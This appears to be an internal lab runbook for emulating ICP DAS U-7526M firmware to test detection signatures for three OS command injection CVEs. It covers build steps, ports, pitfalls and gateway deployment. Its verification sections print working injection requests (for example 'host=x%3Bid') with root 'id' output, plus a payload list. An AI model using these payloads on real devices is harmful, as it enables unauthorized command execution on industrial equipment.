# ICP DAS U-7526M (application runbook)

Written by the `lab/icpdas-128801` lane (CVE-2026-128801, Tools API OS command injection) and
extended by `lab/icpdas-128802` (CVE-2026-128802, Ping function OS command injection) and
`lab/icpdas-128803` (CVE-2026-128803, SetHostname function OS command injection) on the same
firmware. All three lanes had to derive the request shape themselves - the vendor publishes no
per-CVE advisory page and the firmware download is an encrypted blob - so this file is where the
derived facts live, plus the walls no lane's advisory mentioned.

## Lanes on this product

| lane | CVE | endpoint | vuln / patched arm | victim ports | A/B ports | status |
|---|---|---|---|---|---|---|
| `lab/icpdas-128801` | CVE-2026-128801 | `GET /Tools?function=<f>&value=<v>` | 16.0.0.0 / 16.0.3.0 | 8203 / 8204 | 8910/8911 | merged (chain ends 6c6efcde) |
| `lab/icpdas-128802` | CVE-2026-128802 | `GET /Ping?host=<v>` | 16.0.0.0 / 16.0.3.0 | 8205 / 8206 | 8912/8913 | merged (chain ends 69bba618) |
| `lab/icpdas-128803` | CVE-2026-128803 | `GET /SetHostname?hostname=<v>` | 16.0.0.0 / 16.0.3.0 | 8207 / 8208 | 8914/8915 | this branch, `cve/CVE-2026-128803` |

Sixteen functions were fixed in 16.0.3.0 and each got its own CVE. The 128801 lane's
`app/toolsapi.py` `TOOLS` table and route table are the index of which function is which CVE
(`ping`/`host` = 128802, `set_hostname` = 128803, `test_email` = 128805, `test_telegram`/`chat_id`
= 128806, `/VariableInformation` = 128808, `curl` = 128811, `generate_https_certificate` = 128813,
`test_line` = 128815, `web_all_command` = 128816); the 128802 and 128803 lanes read that table
rather than copying it. Two known inconsistencies not to inherit blindly:

* the same lane's **route table** assigns `/AllVariableName` to 128806 and `/VariableInformation` to
  128808, while its **`TOOLS` table** assigns `test_telegram`/`chat_id` to 128806 and has **no**
  128808 entry. The vendor release note settles the pair and the `TOOLS` table wins it:
  `ref/vendor-release-note.txt` line 07 gives 128806 to the **TestTelegram function** and line 09
  gives 128808 to the **VariableInformation API**, so 128806 is reached through the Tools API as
  `function=test_telegram`, `/VariableInformation` = 128808 stands, and the route row was the wrong
  half - **no line of the fix block claims `/AllVariableName`**, which appears in that note only as
  a Bug Fix ("RESTful API: /AllVariableName could not retrieve data"). A future lane must not
  declare 128806 for `/AllVariableName`; the store's negative rows for that path carry the note.
* the **SetHostname parameter is `hostname` per the TOOLS table but `name` in both sibling lanes'
  negative rows** (`/SetHostname?name=u7526m`, written before any 128803 lane existed). The
  convention in "Where a request shape comes from" settles it for the 128803 lane: the TOOLS table
  is canonical, so the endpoint declares `hostname` - and because the endpoint rule is path-scoped,
  the `name=` spelling is claimed too and shipped as a declared positive (the row's note carries the
  history). A future lane must not "correct" the 128803 entry back to `name`.
* the 128801 `PROVENANCE["id_output"]["value"]` used to be the **short** `uid=0(root) gid=0(root)`
  string while its own app and Containerfile require the **long** alpine form (see Preconditions).
  Fixed on the 128801 branch: the field is now `toolsapi.DECLARED_STDOUT["id"].strip()` rather than
  a retyped copy, so the two cannot drift again. The correction is recorded in
  `lab/exploits/CVE-2026-128801/manifest.json` (`bin/correction.py`), not only in a commit message.

## Versions

| arm | version | why this version |
|---|---|---|
| vuln | **16.0.0.0** | the vendor's own version history (`ref/vendor-release-note.txt`, entry dated 2026-07-31) - the last U-7526M release before the fix. Both CVE ranges are `0 .. < 16.0.3.0`, so anything in this line is affected. |
| patched | **16.0.3.0** | the CVEs' own `lessThan` bound and the vendor's 2026-10-15 release. Its line 02 is `Fixed an OS command injection vulnerability in the Tools API. (CVE-2026-128801)` and its line 03 is `Fixed an OS command injection vulnerability in the Ping function. (CVE-2026-128802)`. |

Do **not** reach for 17.0.0.0 as the patched arm just because it is the newest: it is (download page
2026-12-18, release note 2026-12-31) but it is three releases past the fix boundary and its note
says only "Fixed security vulnerabilities in the RESTful API" without naming either CVE. The 17.x
line also adds a RESTful API enable/disable switch, so an arm built from it answers a different
question.

The firmware download (`https://www.icpdas.com/en/download/file.php?num=5537`, 24 MB, plain curl
works) is a **password-encrypted** update archive (`install_update.sh`, `SHA1`, `Version`,
`u-7526m_app.zip`). No web root can be read out of it, so both victims are emulated. The version
history page the entries cite is `file.php?num=5539`; 5537 is the U-7526M archive.

## Where a request shape comes from when the CVE prints none

The ZUSO ART records name a *function*, never a URL, and the work-queue entries carry an empty
`reference_code`. Both lanes therefore declare the shape in `gen_store_entry.PROVENANCE`, with each
fact tagged `advisory` / `vendor-documented` / `lane-declared` / `measured`:

* path style follows the vendor's own I/O Series manual ("RESTful Description": `GET
  /AllVariableName`, `GET|PUT /VariableInformation`), i.e. `GET /<FunctionName>` at the web root - so
  `/Tools?function=...` (128801) and `/Ping?host=...` (128802) are declarations, not quotations;
  `/SetHostname` (128803) is stronger than a declaration: both sibling route tables already carry
  `/SetHostname?name=u7526m` labelled "CVE-2026-128803's surface", so the 128803 lane took that
  spelling from them instead of declaring a third one;
* the **parameter names** come from the 128801 `TOOLS` table (built from the release note's function
  list), which is why 128802 uses `host` rather than inventing `address` or `target`, and why
  128803 uses `hostname` even though the sibling negative rows spell it `name` - the `name=`
  spelling ships as a declared positive under the path-scoped rule, not as the entry's parameter;
* the **command line** `WebAllCommand.sh <function> <value>` is the vendor's dispatcher, named by
  CVE-2026-128816's line in the same release note;
* the payload family (`x;id`, `x%3Bid`, `$(id)`, `%24%28id%29`, `` `id` ``, `x&&echo pwned`) is the
  set `lab/barracuda-151754` uses for CWE-78, so fixtures stay comparable across lanes.

Anything a reviewer cannot trace to one of those four sources should be treated as this repo's
invention, which is what the provenance table is for.

## Build

One command form per lane (the lanes' scripts are the same template, so only the directory differs):

```sh
cd lab/icpdas-128803                                    # or icpdas-128801 / icpdas-128802
<repository>/.venv/bin/python gen_store_entry.py --write-store
<repository>/.venv/bin/python gen_store_entry.py --write-app
./provision.sh                                          # builds BOTH images on ff-apache02
./provision.sh --build-only | --vuln-only | --patched-only
```

`--write-app` **must** follow `--write-store` on a fresh lane (the combined `--write` runs app first
and bakes the empty previous digest into the arm files - `lab/apps/halo.md`), and every later change
to the entry text invalidates the arms and forces an image rebuild, because `app/arms/<arm>.json`
embeds `entry_sha256` and the Containerfile checks it. Adding a route row changes the entry's
fixture notes, so the loop is `--write-store` -> `--write-app` -> `--check-sync` again (the 128802
lane hit this exactly once: adding `GET /Ping` moved `/Ping`'s note from the POST row to the GET row,
which moved the entry sha, which failed `--check-sync` until the store was rewritten).

The full converged sequence, from the 128801 lane, repeated on 128802 and 128803:

```sh
gen_store_entry.py --write-store            # entry exists, verify text still PENDING
gen_store_entry.py --write-app              # app/arms/*.json carry the real entry_sha256
./provision.sh                              # images built, containers started
poc.py --mode both                          # writes measurements.json (EXPLOITED/NOT-VULNERABLE)
gw-ab.py --direct --out <that run dir>      # writes gateway_ab into measurements.json
gen_store_entry.py --write-store --write-app # verify text now quotes both; entry sha moves again
gw-ab.py --direct --out <the same run dir>  # recomputes measurements' entry_sha256 so it
                                             # equals the entry that quotes this A/B - the
                                             # fixed point the 128802 lane converged on
./provision.sh                              # rebuild so the images carry the arms the store cites
```

Host and ports (from `arms.tsv`, the one table): `ff-apache02` (10.20.0.226), reached as
`ssh -i ~/.ssh/fleet_dispatch_key operator@10.20.0.226`, **every podman call is `sudo -n podman`**
(fleet containers are rootful; a plain rootless podman reports them missing). Containers
`ff-icpdas-128803-vuln` on 8207 and `ff-icpdas-128803-patched` on 8208 (the 128801 and 128802
pairs on 8203-8206 are still running from the merged lanes' worktrees). Take the next free pair
from `grep -h port lab/*/arms.tsv` **plus** `ss -tln` **plus** `sudo -n podman ps` **plus** a grep
of the other worktrees (`tmp/worktrees/*/lab/*/arms.tsv`) before claiming one: lane state lives in
other worktrees, and the live `sudo -n podman ps` on ff-apache02 is the only source that cannot lie
about what is already allocated. A/B ports are a separate allocation: 8884/8885 vnu, 8908/8909
halopsa, 8910/8911 icpdas-128801, 8912/8913 icpdas-128802, **8914/8915** icpdas-128803.

`lab/manifest.json` is shared and is *not* byte-identical to `json.dumps` of its own parse, so arm
rows are spliced in textually (the generators' `write_lab_manifest` uses a string-aware bracket
matcher) - never re-render it, because `check_lab_manifest` compares each arm's container row against
the rendered entry exactly.

## Preconditions the advisory assumes and alpine does not ship

* **`/usr/local/bin/WebAllCommand.sh`** - the vendor's own dispatcher, named by CVE-2026-128816's
  line in the release note. `app/WebAllCommand.sh` is `install -m 755`'d into `/usr/local/bin` by the
  Containerfile and prints `printf '%s\n' "$*"` prefixed with its own name, so its stdout is a pure
  function of its argv and the app's shell model can be checked against the real file. `"$*"`, not
  `"$1"`: a quoted multi-word value must survive (`lab/trendnet-155980/app/wifi_dpp` the same).
* **The `id` output.** `DECLARED_STDOUT["id"]` must be byte-identical to what the base image's
  `/usr/bin/id` prints, because the Containerfile compares them and fails the build otherwise. On
  alpine:3.20 that is the **long** form
  `uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)`.
  `lab/trendnet-155980/app/ezmesh.py` ships the short form and would fail; a developer host prints
  `uid=1000(...)`, which is why rows that run `id` are `verifiable: false` off-image and the `echo`
  rows are the portable execution proof.
* **The query string is not parsed.** `urllib.parse.parse_qs` treats `;` as a separator on some
  Python versions, so `host=x;id` would arrive as two parameters and the payload would be silently
  truncated - the victims match requests by exact `(method, target, body)` against their declared
  `ROUTES` instead.
* **A `body_marker` variant has an 8-byte floor enforced by the gateway binary, not by the Python
  checks.** `gateway/src/main.rs` (`body_markers_are_found_and_short_ones_are_refused`) refuses a
  3-byte marker at `Policy::parse`, and `bin/render-gateway-detection.py` /
  `tests/unit/test_signatures.py` do *not* enforce the floor, so a short marker passes the repo checks
  and then fails to load at deploy time. For 128802 the only unavoidable POST literal is `host=` (5
  bytes), which is why that lane is single-variant; 128801 uses `function=` (9 bytes) because its
  `/Tools` path serves sixteen functions and needed narrowing.
* **Bind address / exec-form CMD.** The app binds `0.0.0.0` because `podman run -p 8205:8080`
  forwards to the container's routable address, not its loopback; and an exec-form CMD is not a
  shell, so the build arg goes through `ENV ICPDAS_ARM=${ARM}` before the CMD reads it
  (`lab/mt-144980/Containerfile`'s bug).
* **`app/__pycache__` is deleted from the stage** so a host `.pyc` never enters the build context
  (`lab/halopsa-160777/provision.sh`).
* **`app/WebAllCommand.sh` must be committed executable (git mode 100755).** The 128802 lane's copy
  shipped at 100644, so a lane that copied it got a stub `/bin/sh` could not execute and the
  host-side `--execute` failed every portable row (`/bin/sh printed ''`) while the image never
  noticed - the Containerfile `install -m 755`s the stub (friction-264, now fixed at 100755 and
  pinned by `tests/unit/test_lab_weballcommand_mode.py`, which checks the index mode of every
  tracked copy, that all copies are the same blob, and that each one executes through
  `/bin/sh -c` with its app directory on PATH). `git update-index --chmod=+x` is how the mode
  lands. Check with `git ls-files -s` before trusting a copied app, and run
  `python3 app/<x>.py --arm vuln --execute` on the host, not only in the build.
* **`ref/` is not created by `git show`**: `git show <branch>:lab/icpdas-128802/ref/x.txt >
  lab/icpdas-128802/ref/x.txt` fails with "No such file or directory" unless `mkdir -p` ran first -
  the file exists in git but the directory does not exist until something makes it.
* **NVD answers 403 to curl** from this host (`/vuln/detail/CVE-...` is bot-blocked, not missing), so
  cite `CVEProject/cvelistV5` (`cves/2026/128xxx/CVE-....json`) in the entry's source list.

## Verification

```sh
# the exploit request, answered by both containers (read from app/arms/vuln.json, never retyped)
curl -s 'http://10.20.0.226:8205/Ping?host=x%3Bid'
#   vuln    {"command":"WebAllCommand.sh ping x;id",
#            "output":"WebAllCommand.sh: ping x\nuid=0(root) gid=0(root) groups=...\n", ...}
curl -s 'http://10.20.0.226:8206/Ping?host=x%3Bid'
#   patched {"command":"WebAllCommand.sh ping 'x;id'","output":"WebAllCommand.sh: ping x;id\n", ...}
# negative controls, both arms: `/`, `/favicon.ico`, `/Tools?function=ping&value=x%3Bid`
# (CVE-2026-128801's surface), `/AllVariableName`, `/VariableInformation?var0=U-7504M_DI.DI0`,
# `/SetHostname?name=u7526m` (128803) and the near miss `/Pings?host=x%3Bid`.
python3 lab/icpdas-128802/app/pingapi.py --arm vuln --self-test
python3 lab/icpdas-128802/app/pingapi.py --arm vuln --execute   # RAN the portable rows, SKIPs the
                                                                 # image-dependent ones
<repository>/.venv/bin/python lab/icpdas-128802/poc.py --mode both
<repository>/.venv/bin/python lab/icpdas-128802/gw-ab.py --direct \
    --out data/lab/poc-runs/CVE-2026-128802-<stamp>     # run from the repo root, see Walls
```

The Containerfile is what makes the vuln arm's claim a measurement rather than a promise: it asserts
`ARM_FLAGS[ARM].version == arms.tsv`, asserts `app_sha256()` against the shipped file, installs the
stub and checks its output against the model, runs `/usr/bin/id` and compares it with the declared
table, then greps the arm's own `--dump-response` of the graded request for that uid line (vuln) or
for the quoted value *and the absence of any uid line* (patched), and writes all of it to
`/opt/app/build-probe.txt` inside the image.

Current measurements - see `lab/icpdas-128802/measurements.json` and
`lab/exploits/CVE-2026-128802/manifest.json` for the recorded run; the store entry's `verify:` text is
generated from that file, which is why an entry whose measurements change must be regenerated and
rebuilt (`lab/vnu-161211/gen_store_entry.py` documents the ordering).

The same block for **128801**, from its own lane (the two lanes differ only by directory and by the
`function=`/`host=` parameter):

```sh
# the exploit request, answered by both containers (read from app/arms/vuln.json, never retyped)
curl -s 'http://10.20.0.226:8203/Tools?function=ping&value=x%3Bid'
#   vuln    {"command":"WebAllCommand.sh ping x;id",
#            "output":"WebAllCommand.sh: ping x\nuid=0(root) gid=0(root) groups=...\n", ...}
curl -s 'http://10.20.0.226:8204/Tools?function=ping&value=x%3Bid'
#   patched {"command":"WebAllCommand.sh ping 'x;id'","output":"WebAllCommand.sh: ping x;id\n", ...}
# negative controls, both arms: `/`, `/favicon.ico`, `/Ping?host=x%3Bid` (CVE-2026-128802's surface),
# `/AllVariableName`, `/VariableInformation?var0=U-7504M_DI.DI0`, `/SetHostname?name=u7526m` and the
# near miss `/Toolses?function=ping&value=x%3Bid`.
python3 lab/icpdas-128801/app/toolsapi.py --arm vuln --self-test     # 26 routes, 0 problems
<repository>/.venv/bin/python lab/icpdas-128801/poc.py --mode both
<repository>/.venv/bin/python lab/icpdas-128801/gw-ab.py --direct \
    --out data/lab/poc-runs/CVE-2026-128801-20270101T155841Z          # run from the repo root, see Walls
```

(`lab/icpdas-128801/measurements.json`: poc 26/26 rows on both arms, `EXPLOITED` on the vuln arm and
`NOT-VULNERABLE` on the patched one; gateway A/B with the entry 29 probes -> 23 inline / 22 claims,
without it 29 probes -> 0 inline / 0 claims / 29 proxied.)

The same block for **128803**, from its own lane (the three lanes differ only by directory and by the
`hostname=` parameter):

```sh
# the exploit request, answered by both containers (read from app/arms/vuln.json, never retyped)
curl -s 'http://10.20.0.226:8207/SetHostname?hostname=u7526m%3Bid'
#   vuln    {"command":"WebAllCommand.sh set_hostname u7526m;id",
#            "output":"WebAllCommand.sh: set_hostname u7526m\nuid=0(root) gid=0(root) groups=...\n", ...}
curl -s 'http://10.20.0.226:8208/SetHostname?hostname=u7526m%3Bid'
#   patched {"command":"WebAllCommand.sh set_hostname 'u7526m;id'","output":"WebAllCommand.sh: set_hostname u7526m;id\n", ...}
# negative controls, both arms: `/`, `/favicon.ico`, `/Tools`, `/Tools?function=ping&value=x%3Bid`,
# `/Tools?function=set_hostname&value=u7526m%3Bid` (128801's surface), `/Ping?host=x%3Bid`
# (128802's surface), `/AllVariableName`, `/VariableInformation?var0=U-7504M_DI.DI0` and the near
# miss `/SetHostname2?hostname=u7526m%3Bid` - the uri_regex misses it, but the folded prefix
# `/sethostname` claims it, and the row exists to state that trade rather than hide it.
python3 lab/icpdas-128803/app/sethostnameapi.py --arm vuln --self-test     # 22 routes, 0 problems
python3 lab/icpdas-128803/app/sethostnameapi.py --arm vuln --execute       # RAN the portable rows
<repository>/.venv/bin/python lab/icpdas-128803/poc.py --mode both
<repository>/.venv/bin/python lab/icpdas-128803/gw-ab.py --direct \
    --out data/lab/poc-runs/CVE-2026-128803-20270102T032130Z   # run from the repo root, see Walls
```

(`lab/icpdas-128803/measurements.json`: poc 22/22 rows on both arms, `EXPLOITED` on the vuln arm and
`NOT-VULNERABLE` on the patched one; gateway A/B with the entry 25 probes -> 20 inline / 19 claims,
without it 25 probes -> 4 inline / 4 claims - the four are the sibling entries' surfaces, present in
both policies because an A/B arm renders the whole store minus one CVE. The 128802 lane's without
arm was 0/0 only because its sibling's entry was not in the store yet at that time; expect a
non-zero without arm once siblings merge.)

### Putting the policy on the listener (what the manifest's `deployment` block quotes)

```sh
# 1. render from the commit whose entry you are deploying - full 40-char hash, see Walls
HEAD_SHA=$(git rev-parse HEAD)
.venv/bin/python bin/render-topology.py --topology behind-lb-plain \
    --host build01.lab --backend http://10.20.0.226:8203 \
    --trusted-proxy 10.20.0.0/24 --bind 127.0.0.1:8806 \
    --spool-dir var/deploy/spool --map var/deploy/quarantine.map \
    --source-commit "$HEAD_SHA" --out var/deploy/policy.toml
# 2. the shared listener keeps one transient unit; replace it rather than reloading a stale policy
sudo -n systemd-run --unit=fleet-filter-gateway --uid=operator \
    --property=WorkingDirectory=$PWD \
    --property=StandardOutput=append:$PWD/var/deploy/gateway.log \
    --property=StandardError=append:$PWD/var/deploy/gateway.log \
    <repository>/dist/fleet-filter-gateway --policy $PWD/var/deploy/policy.toml
echo "$(systemctl show fleet-filter-gateway -p MainPID --value)" > var/deploy/gateway.pid
# 3. prove the reload, then record the session the ledger cites
bash bin/gateway-reload.sh --pid var/deploy/gateway.pid --log var/deploy/gateway.log
.venv/bin/python bin/lab-session.py --name cve-2026-128801-deploy \
    --probes lab/icpdas-128801/session-probes.json --url http://127.0.0.1:8806 \
    --policy var/deploy/policy.toml --gateway <repository>/dist/fleet-filter-gateway \
    --no-victim-log --drain
```

Step 1 and step 2 in that order matters when the policy is *already* running: start the unit on the
policy it has, then render the new one over it and reload, and `gateway-reload.sh` answers with the
real `sha256=<old> -> sha256=<new>` pair. Render first and start second and there is nothing left to
reload - the script can only report `unchanged`. And when **no unit is running at all** (the 128803
lane's situation: the previous lane's unit had been stopped and nothing held 8806), step 2 starts the
unit from the new policy and the reload answers `policy reload: unchanged` on that policy's sha -
still a real confirmation that the listener serves it, and the honest thing to record, not a
missing old->new pair.

## Walls

* **`poc.py --out` and `gw-ab.py --out` are not resolved the same way.** `poc.py` resolves a relative
  `--out` against the repo root (`REPO`), `gw-ab.py` resolves it against the current directory, so
  running `gw-ab.py --out data/lab/poc-runs/...` from the lane directory creates a second, lane-local
  `data/` tree - and both times it happened on the sibling lane the command **exited 0**. Run it from
  the repo root or pass an absolute path.
* **`GATEWAY` defaults to a stale binary on this host.** The template default is
  `~/.cache/fleet-filter-gateway/target/release/fleet-filter-gateway`; the current build is
  `<repository>/dist/fleet-filter-gateway`. The lane scripts resolve `$GATEWAY`,
  then `$REPO/dist`, then the shared checkout's `dist/`, then the cargo cache.
* **`gw-ab.py` refuses to start when its A/B ports are already listening** (friction-108: a stranded
  gateway makes the run measure a policy that no longer exists). If a previous run was killed, clear
  the port before retrying - and use a port pair nobody else holds, which is how 8912/8913 were
  chosen here.
* **`session-probes.json` needs a unique loopback source per probe.** `source_for(index)` gives probe
  *i* the address `127.0.1.<i+1>` because the gateway quarantines per source with a 300 s memo
  (`map_memo_ttl 300`): probes sharing an address measure the memo instead of the rule
  (`lab/dotnet-142748` read 40 rows as 40 claims). A malformed address (the three-octet template that
  produced `127.0.0.2.2`) makes every row answer nothing while the run exits 0 - the harness never
  validates the address (friction-107).
* **`session-probes.json` must contain a group named exactly `after`**, because `bin/lab-session.py`
  only runs the controller's spool drain when that group exists; without it the session records
  `drains: 0`.
* **`bin/store-sync.py` reads the flag name out of the generator's own source** - the literal string
  `'--check-sync'` must appear quoted in the file, or a lane whose checks pass reads as `no-check`.
  Related: `--check-tests` exits 0 when PyYAML is missing, so a missing dependency also looks like a
  passing signature check.
* **`json.dumps(variant["match"]["body_marker"]))` - a bracket turned into a paren** in the first
  `gen_store_entry.py`: `python3 -m py_compile` said *closing parenthesis does not match opening
  bracket* at a line ruff flagged as three errors. A copy-paste from `lab/halopsa-160777` is not a
  substitute for compiling the copy.
* **A `body_marker` variant may only be declared by rows that have a body.** `fixtures()` takes a body
  variant's positives from `row["body"]`, so a `GET` row declaring `tools_api_function_body` would
  contribute the empty string - which the marker cannot be found in, and which `check_variants`
  rejects ("...: negative fixture /Tools matches the uri_regex it is supposed to miss" is the same
  class: a row that matches a variant's regex must declare that variant). The route row
  `GET /Tools` (the API's tool list) matches `^/[Tt]ools$`, so it has to declare `[T]`; the three
  `POST /Tools` rows are the only ones that declare `[T, B]`.
* **The `X-Fleet-Filter-Class` header is per row, not per session, and `normal;source=stale-map` means
  the map refused the entry for age** (`gateway/src/classify.rs:93-95,365-382`) - quote it per row from
  `requests.jsonl` instead of summarising (inherited note, `lab/apps/halo.md`).
* **`bin/gateway-stop.sh` does not run** (`SyntaxError: closing parenthesis ')' does not match opening
  parenthesis '['`, line 42) - stop a transient listener with `systemctl stop fleet-filter-gateway`
  or by killing the pid in `var/deploy/gateway.pid` (inherited from `lab/apps/vnu.md`).
* **`bin/gateway-reload.sh` only confirms a reload the gateway itself logged**, looked up in
  `--log`, the pid's stdout/stderr target, the unit's `StandardOutput=` (recent deploys use
  `systemd-run --property=StandardOutput=append:<file>`, whose output never reaches the journal), then
  `journalctl`. Exit 0 confirmed, 1 rejected/unconfirmed, 2 signal failed.
* **Rotating the shared listener means replacing the unit, not reloading it.** One
  `fleet-filter-gateway` transient unit holds `127.0.0.1:8806` and its argv bakes in `--policy <path>`,
  so SIGHUP re-reads the *same* file; a new lane's deploy must stop the old unit and start one pointing
  at the new `var/deploy/policy.toml`. Deploys on this host rotate one shared listener between lanes,
  so deploying 128802 takes the listener away from whichever lane held it (see
  `lab/exploits/CVE-2026-128802/manifest.json`'s `deployment.reason_old_policy_replaced`).
* **`bin/render-topology.py --source-commit` needs the full 40-char hash** - an abbreviated one
  silently renders a wrong provenance line into `var/deploy/policy.toml`.
* **`bin/render-topology.py` also warns and succeeds** on a template render: `wrote <out> but could not
  create the declared spool directory /var/lib/fleet-filter-gateway/spool: [Errno 13] Permission
  denied` - the default spool path is root-owned, the file is still written, and passing
  `--spool-dir var/deploy/spool` silences it. An exit 0 with a warning is not a failed render.
* **A store change is not shipped until the generated files carry it.** `deploy/topologies/*/*.toml`
  and `site/index.html` are rendered from the store, so a branch that edits
  `controller/signatures/signatures.yaml` has to re-render all three policies and the ticker in the
  same branch or `bin/check.sh --all` fails on a stale `store_sha256` (128802 shipped this as
  `chore(lane)` 89d9c6ec, 128801 as `chore(deploy)` 083aed1d; the rendered `source_commit` is the
  commit the render ran from, so the render commit is always the last content commit).
* **`controller/signatures/signatures.yaml` appends entries chronologically**, not sorted by CVE id,
  so a rebase conflict against a sibling lane that merged first is resolved as *main's file + this
  lane's entry block appended at the end* - hand-sorting breaks the store convention, and
  `gen_store_entry.py --check` is what proves the union still parses and holds no duplicate id.
* **`lab/manifest.json` per-host keys are `name, ip, role, expected`** - the key is `expected`, not
  `victims`. A conflict inside one host's `expected` array usually needs the `},` + `{` separator the
  conflict block dropped back, and `python3 -c "import json; json.load(open(...))"` is the check.
  `docs/EXPLOIT-CORPUS.md` likewise appends one section per lane in ship order, so keep both sections
  rather than letting one side win.
* **`git commit` can refuse a message for length** - `bin/commit-lint.py` (a commit hook) allows a
  subject of 72 characters and body lines of 100, requires a `type(scope):` prefix and no trailing
  period. `git commit --amend --no-edit` re-runs it, so fixing the message is what lands, not the
  amend flag.
* **`unzip -l` on the firmware archive succeeds with any password** because listing does not decrypt;
  test candidate passwords with `unzip -t -P <pw>` or you will conclude the archive is openable.
* **The worktree's `var/` is gitignored** and only exists after a deploy; `var/deploy/policy.toml` from
  a branch cannot be checked out, so a new lane renders its own.
* **A rebase rewrites the commits the deploy record cites, and the record does not follow.** The
  128803 lane rebased onto main `274f2341` and found its manifest's deployment block, the corpus
  section and the session's `git_head` all naming pre-rebase hashes (`1e19c002`, `2d04aba4`,
  `a91e065a`) that no longer existed on the branch. The repair is the re-record the 128801 and
  128802 lanes used: save the old session directory under a timestamped name, re-render
  `var/deploy/policy.toml` from the post-rebase head (full 40-char `--source-commit`), reload with
  `bin/gateway-reload.sh` - a re-render of the same file answers with the real old->new sha pair,
  not `unchanged` - re-run `bin/lab-session.py` under the same session name from that head, then
  move the manifest's deployment block, the sessions list and the corpus section onto the
  post-rebase commits. The store is unchanged by a rebase, so `store_sha256` stays and the three
  shipped topologies only differ in their volatile `source_commit` line; re-render them last, in
  the final commit, per the convention that the render commit is the last content commit.

## Gotchas

* Scope. Each entry covers one endpoint of a firmware that fixed sixteen at once. A `GET
  /Ping?host=10.30.1.1` from the operator's own web UI is claimed by this entry too - that is the
  accepted cost of an endpoint rule on an embedded device (`lab/f5-145717`, `lab/trendnet-155980`
  state the same trade), and `/Pings?host=x%3Bid` is a documented over-match because the gateway
  prefix-matches `/ping` even though the `uri_regex` misses it. The 128803 entry carries the same
  two costs for `/SetHostname`: the operator's clean `?hostname=u7526m` is claimed, the sibling
  lanes' `?name=u7526m` spelling is claimed whatever the device answers it, and
  `/SetHostname2?hostname=u7526m%3Bid` is claimed by the folded prefix `/sethostname` even though
  the `uri_regex` misses it.
* The patched arm models **only** the command-injection fix. 16.0.3.0 also added the authentication
  check (CVE-2026-128800); if that entry lands on this image, the patched arm starts answering 401 and
  every digest in the lane moves with it - both lanes record the omission deliberately.
* `response_profile_default: generic_slow`: both arms answer 200 and only the body differs, so there is
  no app-shaped 400/404 for a tarpit to imitate (`docs/spec/DETECTION-INPUTS.md` section 4).
* Ledger vocabulary: a signature that matches and answers inline is `blocked`, not `neutralized` -
  `bin/exploit-regress.py` refuses `neutralized` paired with `control_stopped_it: match`, because
  `neutralized` requires a downgrade or a reframe.
* `review_by` follows the store convention measured on the published store (added + 181/182 days for
  non-KEV entries): `added 2027-01-01`, `review_by 2027-07-01`.
* The control host's clock is EST while manifests record UTC; convert before comparing a
  `systemctl ... ExecMainStartTimestamp` against a manifest's `deployment.at`
  (`lab/apps/dlink.md`'s trap). The control node records itself as `operator-Venus-series`
  (10.20.1.148).
